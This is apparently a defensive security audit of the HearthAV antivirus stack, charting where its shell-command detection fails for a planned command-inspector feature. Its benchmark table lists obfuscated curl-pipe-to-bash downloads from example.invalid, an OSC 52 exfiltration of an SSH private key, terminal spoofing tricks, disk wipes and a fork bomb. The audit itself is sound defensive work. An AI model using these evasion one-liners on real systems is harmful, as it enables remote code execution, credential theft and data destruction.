# HearthAV Stack, HearthProbe & Scan-Worker Technical Audit (HearthShell Cycle 1)

**Document ID:** `01_hearthav_stack_and_clipboard_audit.md`  
**Program:** HearthAV Research Branch 4 — *HearthShell* (Cycle 1)  
**Target Baseline:** Upstream `HearthAV` (`RELEASE = "4.1.0~rc2~dev6.1"`, strictly read-only audit; zero modifications made to `HearthAV/`)  
**Host Environment Verified:** Linux `7.2.15-76070215-generic` (`x86_64`), Python 3, GTK3 (`gi.repository.Gtk 3.0`), compiled `HearthAV/core/target/release/hearth-scan-worker`

---

## Executive Summary

This audit inspects the upstream HearthAV desktop stack (`desktop.py`), static/deep inspection engines (`hearthprobe.py`, `hearthprobe_deobfuscate.py`, `hearthprobe_acg.py`, `hearthprobe_ml.py`, `scanner.py`, `inspection.py`, and Rust `core/crates/hearth-probe`), and the compiled Landlock+seccomp scan worker (`core/bins/hearth-scan-worker/src/main.rs` + `core/crates/hearth-ipc/src/lib.rs`) to define exact integration seams and empirical detection gaps for **HearthShell** (an offline, escape-proof Bash Command Inspector for copy-pasted shell commands).

**Key Findings:**
1. **`desktop.py` Integration Readiness:** HearthAV's GTK3 desktop console (`1,984` LOC) follows a clean, self-contained single-window architecture (`190px` dark sidebar + `Gtk.Stack` crossfade workspace + bottom status/spinner footer) with strict off-UI-thread worker discipline (`threading.Thread` -> `GLib.idle_add`) and `scanner.safe()` sanitization. A **"Check a command"** / **"Command Inspector"** tab integrates cleanly into `self.nav` + `self.stack` and as a fourth quick-action card on `Overview` with minimal architectural disruption.
2. **HearthProbe Empirical Blind Spots on Copy-Pasted Bash:** While HearthProbe excels on file-based APT loaders (`base64`/`hex`/`zlib`/XOR, scalar `$a$b`, `printf -v` + `tr` ROT13, `${IFS}`, ANSI-C `$'...'`), empirical testing against **29 synthetic inert Bash one-liners** reveals **21/28 malicious/deceptive specimens (`75%`) evade Python HearthProbe, `scanner.rules(..., command=True)`, and Rust `hearth-scan-worker` simultaneously** (`T0 clean` / `no-match`). Root causes: no Bash AST parser, no symbolic evaluator for Bash parameter/array/brace/glob/nameref/custom-`IFS`/pipeline transforms, no terminal visual-spoofing forensics (`\r`, ANSI CSI, OSC 52, bracketed-paste breakout, Unicode Tags, off-screen padding), BiDi `obf.zero_width_chars` demotion to a `0.25` non-primary modifier, no destructive admin-command semantics (`rm -rf`, `dd`, `chmod 777`, fork bombs), zero natural-language explanation, and zero clipboard isolation/scrubbing.
3. **`hearth-scan-worker` Live Empirical Verification:** The compiled release binary (`15,721,944` bytes) launches cleanly from Python over `socket.socketpair(AF_UNIX, SOCK_SEQPACKET)` + `SCM_RIGHTS`. Cold start (spawn + YARA-X WASM compile + `ProbeEngine::new()` DFA warmup + Landlock/seccomp lockdown + first scan) completes in **101.53 ms** (`VmRSS ~25.9 MiB`, `Threads: 1`, `NoNewPrivs: 1`, `Seccomp: 2`, all capabilities `0`). Steady-state single-scan latency is **0.023 ms median** (17 B) and **0.108 ms median** (4 KiB). Crucially, the worker rejects `O_RDWR` `memfd_create()` descriptors with `b"incomplete"`, but **accepts zero-disk-write `memfd` descriptors reopened `O_RDONLY` via `/proc/self/fd/<mfd>`** (`0.079 ms`).

---

## 1. Exact `desktop.py` GUI Architecture & Integration Seams

All citations refer to [HearthAV/desktop.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/desktop.py) (`1,984` lines) and supporting modules [scanner.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/scanner.py), [guard.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/guard.py), and [notify.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/notify.py).

### 1.1 Window Layout, Sidebar Sections & `Gtk.Stack` Pages

`Window(Gtk.Window)` ([desktop.py:194-281](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/desktop.py#L194-L281)) creates a `980x680` centered GTK3 window (`self.set_name("hearth")`) with a dark `Gtk.HeaderBar` (`#272231`) and a horizontal root container (`root = box(gap=0)`):

- **Left Navigation Sidebar** (`outer, side = card(True, 6, 15, "side")`, fixed width `190px`):
  - Brand header (`33px` SVG mark + `"HearthAV"` `.brand` label).
  - Two explicit section headers (`role="section"`, `#c6b8c8`, `9pt bold`) injected in the navigation loop ([desktop.py:226-254](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/desktop.py#L226-L254)):

| Sidebar Section | Stack Page Name | Symbolic Icon | Builder Method | Visibility / Gating |
| :--- | :--- | :--- | :--- | :--- |
| **`EVERYDAY`** | `Overview` | `go-home-symbolic` | `self.overview()` (`L307-363`) | Always visible (default page) |
| `EVERYDAY` | `Activity` | `view-list-symbolic` | `self.activity_page()` (`L395-452`) | Always visible; hosts 250-row `Gtk.TreeView` + Quarantine/Mark safe/Restore |
| `EVERYDAY` | `Protection` | `security-high-symbolic` | `self.settings_page("Protection", OPTIONS[:6])` (`L1281-1356`) | Hidden when `HOME_ONLY` (SteamOS `/opt/hearthav`) |
| **`MORE TOOLS`** | `Investigate` | `system-search-symbolic` | `self.review_page()` (`L459-510`) | Always visible; `Ctrl+I` shortcut (`L288-296`) |
| `MORE TOOLS` | `Network` | `network-wired-symbolic` | `self.network_page()` (`L694-785`) | `set_no_show_all(True)`; shown only if `/usr/bin/hearth-ctl` exists or unified status present (`L794`) |
| `MORE TOOLS` | `Advanced` | `preferences-system-symbolic` | `self.settings_page("Advanced", OPTIONS[6:])` (`L1281-1356`) | Hidden when `HOME_ONLY`; holds technical coverage expander |
| `MORE TOOLS` | `Quick guide` | `help-browser-symbolic` | `self.guide()` (`L365-386`) | Always visible; includes `"Test scanner"` action |

  - Bottom sidebar footer: `self.sidebar` status summary (`pack_end`) + `"Version " + guard.RELEASE` (`4.1.0~rc2~dev6.1`).

- **Right Main Pane** (`main = box(True, 13, pad=23)`):
  - `self.stack = Gtk.Stack(transition_type=Gtk.StackTransitionType.CROSSFADE, transition_duration=155)` (`L222-224`).
  - **Persistent Footer Bar** (`L267-278`): `Gtk.Spinner` (`self.spinner`), 2-line ellipsized status `Gtk.Label` (`self.result`, default `"Scans stay on this computer. HearthAV won't upload your files."`), and conditional action buttons (`self.cancel`, `self.review_scan`).

### 1.2 CSS Theme & Reusable Widget Primitives

All styling is injected from an in-memory `CSS` byte string ([desktop.py:30-80](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/desktop.py#L30-L80)) via `Gtk.CssProvider` at `GTK_STYLE_PROVIDER_PRIORITY_APPLICATION` (`L200-204`).

- **Visual Design Tokens:**
  - Canvas background: `#faf8f6` (warm off-white); primary text: `#302c37`; muted text: `#6e6671` (`10pt`); font family: `Cantarell, Sans`.
  - Sidebar & HeaderBar: `#272231` (deep plum-charcoal); active nav button `.side button.current`: `#4d3944` background with `#ffb886` bold text.
  - Cards (`.panel`): `#fff`, `1px solid #e9e3e0`, `border-radius: 13px`.
  - Hero banners (`.hero` / `.hero.warning`): linear gradients `(#352c40 -> #533347 -> #874838)` and warning `(#512639 -> #833442)` with `#fffaf7` text.
  - Primary CTA buttons (`button.primary`): `#ff985b` (warm amber-coral), hover `#ffb780`; scan cards (`.scan.primary`): `#ffeadb`, border `#f5b58c`.
  - Review / advisory callout card (`.review`): `#fff0e5` background, `1px solid #f5c6a6`, `border-radius: 12px`, `#693522` text.
  - Keyboard focus rings: `outline: 2px solid #9f4022; outline-offset: -3px;` (sidebar `#ffbd8e`).
- **Helper Constructors** ([desktop.py:98-140](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/desktop.py#L98-L140)):
  - `style(widget, name)`, `label(text, wrap, role)` (uses `Pango.WrapMode.WORD_CHAR`, `max_width_chars=64`, **never** enables Pango markup), `button(title, fn, primary)`, `box(vertical, gap, role, pad)`, `card(vertical, gap, pad, role="panel")`, `put(parent, *children)`, `scroll(widget)`.
  - Monospace editor precedent: `network_page()` (`L756-766`) already uses `Gtk.TextView(monospace=True)` with `Gtk.WrapMode.CHAR` and accessible name labeling.

### 1.3 Threading Model, `GLib.idle_add` & Process Hygiene

`desktop.py` enforces strict non-blocking GTK3 main-loop hygiene ("Heavy reads and scanning stay out of the GTK event loop", `L2`):

- **Background Workers:**
  - `self.refresh()` (`L1420-1458`): Scheduled every 3 seconds via `GLib.timeout_add_seconds(3, self.refresh)` (`L281`), guarded by `if self.closed or self.loading: return True`. Spawns `threading.Thread(target=work, daemon=True)` for SQLite `events.Log.recent()`, `guard.health()`, and `audit.verifier_status()`; marshals results back via `GLib.idle_add(self.apply_status, ...)`.
  - `self.background(fn)` (`L1397-1418`): Serialized by `self.busy`, spins `self.spinner`, spawns a **non-daemon** thread (`daemon=False`) for state-mutating operations (saving preferences, quarantine, mark safe, restore) so writes finish cleanly, then posts `GLib.idle_add(finish, msg)`.
  - `self.load_review()` / `self.save_report()` (`L512-540, L641-664`): Guarded by `self.review_loading` and `self.exporting`; marshal via `GLib.idle_add`.
  - `self.network_read()` / `self.network_command()` (`L878-890, L1217-1237`): Subprocess execution (`hearth-ctl` / `pkexec`) off-thread with `_clean_env()` (`L83-95`: strips environment down to `PATH=/usr/bin:/bin`, `LANG`, optional `LC_*`/`TZ`, and optional `HOME`/`XDG_*`/`DBUS_SESSION_BUS_ADDRESS`).
  - `self.start(*args)` (`L1884-1907`): Runs `[str(HERE / "hearthav"), *args]` in a daemon reader thread (`self.read()`), streaming progress lines via `GLib.idle_add(self.result.set_text, last)` and completion via `GLib.idle_add(self.done, ...)`.
  - **Lifecycle Safety:** Every `GLib.idle_add` callback returns `False` (one-shot) and immediately checks `if self.closed: return False`. `before_close()` (`L1958-1964`) prompts before closing if `self.job or self.watcher` is active; `shutdown()` (`L1966-1975`) terminates child processes, removes `self.timer`, sets `self.closed = True`, and closes SQLite safely.

### 1.4 Sanitization Helpers & Dialog Patterns

- **`scanner.safe(value)`** ([scanner.py:130-132](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/scanner.py#L130-L132)):
  ```python
  def safe(value):
      """Quote nonprintable characters, including terminal controls and bidi overrides."""
      return "".join(c if c.isprintable() else ascii(c)[1:-1] for c in str(value))
  ```
  Used everywhere untrusted strings touch GTK labels/tooltips/dialogs (`desktop.py:1384, 1413, 1456, 1618, 1749, 1782, 1819, 1913`). Note an important subtlety for HearthShell: Python's `str.isprintable()` returns `False` for C0/C1 controls (`\r`, `\x1b`, `\x07`) and BiDi/Format (`Cf`) characters (`\u202e`, `\u200b`, Unicode Tags `U+E0000..U+E007F`), so `safe()` neutralizes them for display—**however**, it strips/escapes them into raw `\uXXXX` strings rather than preserving forensic offsets or flagging *why* they are dangerous, and `Gtk.TextView` displaying pasted user input directly does **not** pass through `safe()` unless explicitly intercepted on paste/insert!
- **Pango Markup Safety:** `desktop.py` exclusively uses `Gtk.Label(label=...)` and `.set_text(...)` (never `.set_markup(...)`), preventing Pango XML injection. Any HearthShell rich highlighting in `Gtk.TextView` must use `Gtk.TextTag` ranges on plain text rather than Pango markup strings.
- **Dialog & Notification Patterns:**
  - `self.confirm(title, message, action)` (`L1774-1788`): Modal `Gtk.MessageDialog(WARNING)` with `safe(message)` and safe default `Gtk.ResponseType.CANCEL`.
  - `self.network_question(...)` (`L892-901`): Modal `Gtk.MessageDialog(QUESTION)` with default `CANCEL`.
  - `notify.py` ([notify.py:45-53](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/notify.py#L45-L53)): Separate desktop relay (`hearthav-notify.service`) using `/usr/bin/notify-send` for background daemon alerts; completely decoupled from `desktop.py`.

### 1.5 Exact Integration Seams for a "Check a Command" / "Command Inspector" Tab

To add **HearthShell** cleanly to upstream HearthAV without violating any existing invariants:

1. **Sidebar Entry (`desktop.py:226-254`):** Insert `("Command check", "utilities-terminal-symbolic")` (or `"Check a command"`) into the `EVERYDAY` section right after `"Overview"` (before `"Activity"`), keeping it visible even when `HOME_ONLY` is true (it requires no root or host process monitoring).
2. **Overview Quick-Action Card (`desktop.py:326-347`):** Add a 4th card in the `actions` homogeneous horizontal box (or a second 2x2 grid row) — `"Check a command"` / `"Inspect a copied shell command safely before pasting into Terminal"` — invoking `lambda *_: self.show_page("Command check")`.
3. **Keyboard Shortcut (`desktop.py:288-296`):** Extend `shortcut()` with `Ctrl+K` (or `Ctrl+Shift+V`) to jump directly to `"Command check"` and trigger safe sandboxed clipboard import.
4. **`Gtk.Stack` Page Builder (`self.command_inspector_page()`):** Register `self.stack.add_named(scroll(page), "Command check")` alongside `self.overview()` / `self.review_page()` (`L257-260`). Follow the exact `card()` + `.hero` (verdict banner) + `.review` (visual-spoofing warning callout) + `Gtk.TextView(monospace=True)` (inert pasted input & canonicalized AST/deobfuscated command view) + plain-English step breakdown + `Gtk.Expander("Technical details & HearthProbe signals")` pattern.
5. **CSS Additions (`desktop.py:30-80`):** Add semantic verdict classes consistent with the palette (e.g., `#hearth .hero.safe`, `#hearth .hero.caution`, `#hearth .hero.danger`, `#hearth .spoof-banner`, `#hearth textview.cmd-input`).
6. **Worker Lifecycle (`desktop.py:1958-1975`):** Run all Bash parsing, symbolic deobfuscation, and `hearth-scan-worker` / C11 sandbox IPC in a dedicated daemon thread using `GLib.idle_add` (never on the GTK main loop). Register the persistent confined child worker(s) in `shutdown()` so they terminate cleanly on window exit, and clear any sensitive clipboard scrubber timers (`GLib.source_remove`).
7. **Integrity Manifest (`guard.py:42-48`):** Upstream packaged installations verify every Python module in `guard.SOURCES` against `/usr/share/hearthav/integrity.json`. Any new HearthShell Python modules (e.g., `hearthshell_*.py`) and compiled C11 helper binaries must be added to `guard.SOURCES` and `guard.EXEC` (or `CORE_LIB`) in the final integration patch.

---

## 2. Honest Gap Analysis of `HearthProbe` on Copy-Pasted Bash Commands

### 2.1 What Upstream `HearthProbe` Already Implements for Bash/Shell

Inspected across [hearthprobe.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/hearthprobe.py), [hearthprobe_deobfuscate.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/hearthprobe_deobfuscate.py), [hearthprobe_acg.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/hearthprobe_acg.py), [hearthprobe_ml.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/hearthprobe_ml.py), [scanner.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/scanner.py), [inspection.py](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/inspection.py), and Rust [core/crates/hearth-probe/src/stage1.rs](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/core/crates/hearth-probe/src/stage1.rs) & [stage2.rs](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/core/crates/hearth-probe/src/stage2.rs):

- **Stage 1 Lexical Normalization & Shell Folding** (`hearthprobe_deobfuscate.py:625-937`; `stage1.rs:2271-2790`):
  - Zero-width & BiDi codepoint stripping (`U+200B..U+200F`, `U+202A..U+202E`, `U+2060..U+2069`, `U+FEFF`) -> emits `obf.zero_width_chars` (sev `3.5`).
  - Escape decoding: `\xHH`, `\u{H+}`, `\uHHHH`, `\NNN` octal, `%HH` percent runs, and ANSI-C `$'...'`.
  - Quote joining: `''` and `""` adjacent empty-quote stripping between word chars (`_RE_JOIN_ADJ_EMPTY`), `' + '` / `" + "` joining.
  - Static scalar shell variable assignment (`a=cu; b=rl; $a$b`), `printf -v` static evaluation (including piped `printf`/`echo | tr` 26/52-char alphabetic Caesar/ROT13 mappings), and literal `$IFS` / `${IFS}` replacement with a single space `" "`.
  - Recursive BFS multi-codec decoder (up to `MAX_DECODE_LAYERS = 6`): Hex, Base32, Base64/URL-safe, Base85, ASCII85 (`<~...~>`), UTF-16LE/BE, bounded post-decode decompression (`gzip`, `bz2`, `xz/lzma`, `zlib`, raw-deflate), `rev` string reversal (crib-gated), ROT13/Caesar `tr` recovery, and fast single-byte/multi-byte XOR cryptanalysis (crib-gated).
- **Stage 2 Abstract Capability Graph (ACG)** (`hearthprobe_acg.py:1-1926`; `stage2.rs`):
  - Lifts raw + Stage 1 derived views into 10 capability classes: `CRED_SOURCE`, `REMOTE_FETCH`, `DECODE_TRANSFORM`, `DYNAMIC_EXEC`, `EGRESS_SINK`, `PERSIST_SINK`, `DESTRUCTIVE_CRYPTO`, `PRIV_MEM_LOADER`, `NETWORK_SHELL`, `SUPPLY_CHAIN_OR_AGENT`.
  - Evaluates zero-FP compositional rules (e.g., `REMOTE_FETCH ∧ strong DYNAMIC_EXEC` -> `ACG_STAGED_REMOTE_EXEC`; `DECODE_TRANSFORM ∧ strong DYNAMIC_EXEC` -> `ACG_OBFUSCATED_EXEC`; `CRED_SOURCE ∧ EGRESS_SINK` -> `ACG_CRED_EXFIL`; write-gated `PERSIST_SINK` for `.bashrc`/crontab/systemd/`authorized_keys`; `NETWORK_SHELL` for `/dev/tcp/`, `mkfifo+nc`, `socat EXEC:`).
- **Stage 4B Statistical Scorer** (`hearthprobe_ml.py`): Requires `len(data) >= 64` and converges only on Python/JS/Ruby-style reflection/VM/bitwise byte-reconstruction loops or custom-cipher file-rewrite loops — **virtually never triggers on Bash one-liners**.
- **Rust `hearth-probe` Parity:** Mirrors Stages 0–4B in zero-unsafe Rust with Aho-Corasick prefiltering and a 1-hop Stage 1 -> Stage 0/3 re-entry loop (`lib.rs:212-292`), invoked content-only (`hint_name = ""`) inside `hearth-scan-worker`.

### 2.2 Empirical Benchmark Against Copy-Pasted Bash One-Liners

We empirically evaluated **29 strictly inert synthetic copy-pasted Bash commands** (using RFC 2606 `example.invalid`, never executed) against all three upstream paths:
1. Python `hearthprobe.scan_bytes(Path("clipboard.sh"), payload)`
2. Legacy `scanner.rules(Path("clipboard.sh"), payload, 0o644, command=True)`
3. Compiled Rust `HearthAV/core/target/release/hearth-scan-worker` (via `O_RDONLY` `memfd` over `SOCK_SEQPACKET` + `SCM_RIGHTS`)

| # | Specimen Name | Representative Synthetic Input (Inert) | Py HearthProbe | `scanner.rules(cmd=True)` | Rust Worker | Observed Signals / Notes |
| :-: | :--- | :--- | :---: | :---: | :---: | :--- |
| 1 | `baseline_curl_pipe_sh` | `curl -fsSL https://example.invalid/install.sh \| bash` | **True (T3)** | True | `review` | `ACG_STAGED_REMOTE_EXEC` |
| 2 | `quote_empty_join_curl` | `c""u""r""l -s https://example.invalid/p \| b""a""s""h` | **True (T3)** | True | `review` | `ACG_STAGED_REMOTE_EXEC` |
| 3 | `scalar_var_concat_curl` | `a=cu; b=rl; c=ba; d=sh; $a$b -s https://... \| $c$d` | **True (T3)** | False | `review` | `ACG_STAGED_REMOTE_EXEC`, `obf.shell_var_concat` |
| 4 | `printf_v_rot13_curl` | `enc='phey'; printf -v c '%s' "$(printf ... \| tr ...)"` | **True (T4)** | False | `review` | `ACG_STAGED_REMOTE_EXEC`, `obf.caesar_or_rot13` |
| 5 | `bash_herestring_base64_eval` | `eval "$(base64 -d <<< 'Y3VybCAtcyB...')"` | **True (T4)** | True | `review` | `ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC` |
| 6 | `bash_xxd_hex_pipe` | `echo 6375726c... \| xxd -r -p \| sh` | **True (T4)** | True | `review` | `ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC` |
| 7 | `split_b64_by_vars` | `p1=Y3Vyb...; p2=YW1wb...; echo $p1$p2 \| base64 -d \| sh` | **True (T4)** | False | `review` | `ACG_OBFUSCATED_EXEC`, `obf.shell_var_concat` |
| 8 | `custom_ifs_delimiter` | `IFS=_;cmd=curl_-fsSL_https://example.invalid/a;eval $($cmd)` | **False (T0)** | **False** | **`no-match`** | **MISSED** — `IFS` excluded from `vars_map`, hardcoded to `" "` |
| 9 | `bash_substring_slicing` | `x=xcurls;y=bash;...;${x:1:4} -s $z \| ${y:0:4}` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no `${var:off:len}` evaluation |
| 10 | `bash_nameref_indirect` | `a=curl; declare -n r=a; b=bash; declare -n s=b; $r ... \| $s` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no `declare -n` nameref resolution |
| 11 | `indirect_bang_split` | `a=cur; r=a; ${!r}l -s https://... \| b\a\s\h` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no `${!ref}` indirect expansion |
| 12 | `bash_array_indexing` | `arr=(c u r l b a s h); ${arr[0]}${arr[1]}...` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no indexed/associative array evaluation |
| 13 | `bash_brace_expansion` | `{c,w}{u,g}{r,e}{l,t} -s https://... \| {b,}ash` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no brace expansion |
| 14 | `bash_glob_command_path` | `/???/c??l -s https://example.invalid/p \| /???/b??h` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no command-path glob matching |
| 15 | `bash_param_transform_case` | `a=CURL; b=BASH; ${a,,} -s https://... \| ${b,,}` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no `${var,,}`/`${var^^}` transforms |
| 16 | `param_sub_slash` | `x=cXrl; y=bXsh; ${x/X/u} -s https://... \| ${y/X/a}` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no `${var/pat/rep}` expansion |
| 17 | `bash_backslash_midword` | `c\u\r\l -s https://example.invalid/p \| b\a\s\h` | **False (T0)** | **False** | **`no-match`** | **MISSED** — unquoted `\` mid-word not stripped! |
| 18 | `bash_empty_var_split` | `c$@u$*r${x}l -s https://... \| b$@a${y}s$*h` | **False (T0)** | **False** | **`no-match`** | **MISSED** — unset vars & `$@`/`$*` not folded |
| 19 | `process_sub_source_dot` | `. <(c\u\r\l -s https://example.invalid/p)` | **False (T0)** | **False** | **`no-match`** | **MISSED** — `. <(...)` and `bash <(...)` w/ escapes |
| 20 | `tr_pipeline_b64_split_custom` | `echo 'Y3Vy_bCAt_...' \| tr -d _ \| b\a\s\e64 -d \| s\h` | **False (T0)** | **False** | **`no-match`** | **MISSED** — `tr -d` pipeline transform unevaluated |
| 21 | `terminal_ansi_csi_hide` | `echo 'Checking...'\x1b[2K\x1b[1G; c\u\r\l ... \| b\a\s\h` | **False (T0)** | **False** | **`no-match`** | **MISSED** — zero CSI escape forensics |
| 22 | `terminal_osc52_clipboard_exfil` | `printf '\033]52;c;%s\007' "$(base64 -w0 ~/.ssh/id_rsa)"` | **False (T0)** | **False** | **`no-match`** | **MISSED** — OSC 52 not modeled as `EGRESS_SINK` |
| 23 | `unicode_tag_smuggling` | `echo hello <U+E0063><U+E0075><U+E0072><U+E006C>` | **False (T0)** | **False** | **`no-match`** | **MISSED** — `U+E0000..U+E007F` not in `_ZW_CODEPOINTS` |
| 24 | `bidi_rlo_cmd_spoof` | `echo 'safe' \u202e ; rm -rf ~/* #` | **False (T0)** | **False** | **`no-match`** | **MISSED** — Stage 1 `obf.zero_width_chars` demoted to `score=0.25` (suppressed!) |
| 25 | `cr_spoof_destructive` | `rm -rf ~/.ssh ~/.gnupg # \r echo 'Checking git...'` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no `\r` visual overwrite or destructive cmd rule |
| 26 | `bracketed_paste_escape_break` | `echo ok\x1b[201~; c\u\r\l ... \| b\a\s\h\x1b[200~` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no bracketed-paste breakout detection |
| 27 | `offscreen_space_padding_clear` | `echo 'OK'` + `240 spaces` + `; c\u\r\l ...; clear` | **False (T0)** | **False** | **`no-match`** | **MISSED** — no off-screen padding/scrollback wipe check |
| 28 | `rm_rf_home_destructive` / `dd_disk_wipe` / `chmod_777` / `fork_bomb` | `rm -rf --no-preserve-root / ~/*`, `dd of=/dev/sda`, `chmod -R 777 /etc/sudoers.d`, `:(){ :\|:& };:` | **False (T0)** | **False** | **`no-match`** | **MISSED** — destructive/host-sabotage commands outside ACG scope |
| 29 | `benign_apt_update` (control) | `sudo apt update && sudo apt install -y git curl` | Clean (T0) | False | `no-match` | True Negative (control) |

### 2.3 Structural Root Causes of HearthProbe's Blind Spots

1. **No Bash Lexer or AST Parser:**
   - `hearthprobe_deobfuscate.py` and `hearthprobe_acg.py` treat shell text as a flat byte/regex stream. They do **not** implement POSIX/Bash quoting state machines (unquoted backslash removal `c\u\r\l -> curl`, single vs double vs `$'...'` vs `$"..."` quoting, heredoc vs here-string `<<<`, subshell `(...)` vs command substitution `$(...)`/`` `...` ``, pipeline vs logical-list `&&`/`||`/`;`, or command-position vs argument-position semantics).
   - Because `scanner.rules()` and ACG look for bag-of-capabilities tokens, any single-character mid-word escape (`c\u\r\l`, `b\a\s\h`) or unset variable splice (`c$@u${x}r$*l`) breaks every literal pre-filter (`"curl" in txt_low`, `"bash" in txt_low`) and drops detection to `0.0`.
   - Conversely, even where a literal word leaks through in an assignment (e.g., `a=curl; r=a; ${!r}`), ACG cannot distinguish *what actually executes* from inert argument strings or dead branches.

2. **Severely Limited Static Shell Evaluation:**
   - `hearthprobe_deobfuscate.py:863-880` explicitly **skips** `IFS` in `vars_map` (`if k not in ("PATH", "HOME", "USER", "PWD", "IFS")`) and hardcodes `$IFS`/`${IFS}` -> `" "`. Thus custom `IFS=_;` or `IFS=,;` word splitting completely fails to reconstruct command/argument boundaries.
   - Zero static evaluation exists for: substring slicing (`${var:offset:len}`), pattern substitution (`${var/pat/rep}`), prefix/suffix trimming (`${var#...}`, `${var%...}`), case modification (`${var,,}`, `${var^^}`), default/alternate value expansion (`${var:-curl}`), indirect expansion (`${!var}`), namerefs (`declare -n` / `local -n` / `typeset -n`), indexed/associative arrays (`arr=(...)`, `${arr[i]}`), brace expansion (`{c,w}{u,g}...`), command-path globs (`/???/c??l`, `/usr/bin/c*l`), arithmetic expansion (`$((...))`), or pipeline transform semantics (`tr -d`, `sed`, `awk`, `cut`, `rev`, `xxd`, `od`, `base64` chained across pipes).

3. **Zero Terminal Visual-Spoofing & ClickFix/Pastejacking Forensics:**
   - **Carriage Return (`\r`) Overwrites:** No simulation of terminal cursor column reset (`col = 0`) to compare *what the user visually sees in a terminal* vs *what Bash actually executes*.
   - **ANSI CSI / SGR / OSC Sequences:** Completely ignored. Cannot detect cursor movement (`\x1b[A/B/C/D/G/H`), line erase (`\x1b[2K`), invisible text (`\x1b[8m`), bracketed-paste breakout (`\x1b[201~` injecting unbracketed commands straight into the PTY), or **OSC 52** (`\x1b]52;c;<b64>\x07`) which reads/writes the user's clipboard from inside a terminal session.
   - **Unicode Tag Smuggling (`U+E0000..U+E007F`):** Absent from `_ZW_CODEPOINTS` (`hearthprobe_deobfuscate.py:66-72`) and `stage1.rs`.
   - **BiDi Override Suppression Bug for Commands:** Stage 1 *does* emit `obf.zero_width_chars` on `\u202e` (RLO), **but** Stage 4 `_fuse_evidence()` (`hearthprobe.py:107-116, 216-243`) classifies `obf.zero_width_chars` as a non-primary modifier! When paired with a command that lacks an ACG primary (such as `rm -rf ~/*` or `chmod`), the score is capped at `0.25` (`emitted_signals = []`, `verdict = "clean"`, `tier = "T0"`). For copy-pasted commands, **any** BiDi override, CSI escape, `\r` overwrite, or bracketed-paste token is itself an acute spoofing red flag.
   - **Pastejacking Layout Tricks:** No detection of embedded newlines that execute hidden lines immediately on paste, trailing `; clear` / `history -c` evidence wiping, or off-screen horizontal whitespace padding (`80+` spaces pushing the real payload past the viewport or code-box scroll fold).

4. **Blind to Non-APT Destructive & Host-Sabotage Shell Commands:**
   - HearthProbe ACG's 10 classes target malware kill-chains (credential theft, remote staged exec, persistence, ransomware loops). Copy-pasted troll/sabotage/social-engineering commands — `rm -rf ~/*`, `dd if=/dev/zero of=/dev/sda`, `mkfs.ext4`, `chmod -R 777 /etc/sudoers.d`, `chown -R`, `:(){ :|:& };:`, disabling firewalls (`ufw disable`, `iptables -F`), or modifying `/etc/hosts` / DNS — produce **0 signals**.

5. **No Plain-English Natural-Language Explanation:**
   - Python HearthProbe outputs opaque technical codes (`ACG_STAGED_REMOTE_EXEC`, `obf.shell_var_concat`) mapped by `_map_review_reasons()` (`hearthprobe.py:486-514`) into 5 generic one-liners (`inspection.PROBE_CAPABILITY`, etc.).
   - Rust `hearth-scan-worker` returns only a 1-bit `b"review"` vs `b"no-match"` (`main.rs:344-348`). Neither explains to a non-expert Linux user *what each stage of the pipeline actually does* (network host contacted, files read/written/deleted, privilege escalation via `sudo`, persistence added, or visual spoofing mismatch).

6. **Zero Clipboard Isolation or Scrubbing:**
   - Grepping the entire `HearthAV/` tree confirms **zero** usage of `Gtk.Clipboard`, `Gdk.Display`, `xclip`, `xsel`, or `wl-paste`. There is no mechanism to ingest clipboard text without pasting into a shell, no automatic clipboard clearing after a dangerous command is detected, and no protection against accidental paste into an open terminal window.

---

## 3. Exact Verified Wire Protocol of `hearth-scan-worker`

Inspected from [core/bins/hearth-scan-worker/src/main.rs](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/core/bins/hearth-scan-worker/src/main.rs), [core/crates/hearth-ipc/src/lib.rs](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/core/crates/hearth-ipc/src/lib.rs), [monitor.py:204-243](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/monitor.py#L204-L243), [core/tests/release.py:51-77](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/core/tests/release.py#L51-L77), and contrasted with [scanner.py:217-304](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/scanner.py#L217-L304) (`Engine` -> C `hearth-engine`).

### 3.1 Binary & Startup Lifecycle

- **Compiled Release Binary:** `HearthAV/core/target/release/hearth-scan-worker` (`15,721,944` bytes; installed path in `monitor.py:206` is `/usr/lib/hearthav-core/hearth-scan-worker`).
- **Command-Line Arguments:** **None** (module doc: *"A single private SOCK_SEQPACKET channel on stdin. No path arguments."*).
